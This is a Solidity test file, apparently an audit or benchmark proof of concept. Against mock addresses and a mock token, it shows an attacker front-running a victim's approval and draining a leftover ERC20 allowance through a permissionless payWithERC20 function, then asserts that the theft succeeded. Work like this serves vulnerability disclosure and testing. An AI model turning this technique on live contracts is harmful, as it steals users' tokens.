// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9104_L09_r2 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        // Attacker front-runs the victim's pending approve(2000) by spending the
        // residual ERC20 allowance through the permissionless Payment.payWithERC20.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 1e18, "attacker did not drain residual allowance");
        assertEq(mockToken.allowance(VICTIM, address(blueprint)), 0, "residual allowance not consumed");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        mockToken.mint(VICTIM, 1000e18);
        vm.startPrank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);
        blueprint.userTopUp(address(mockToken), 999e18);
        vm.stopPrank();
    }
}

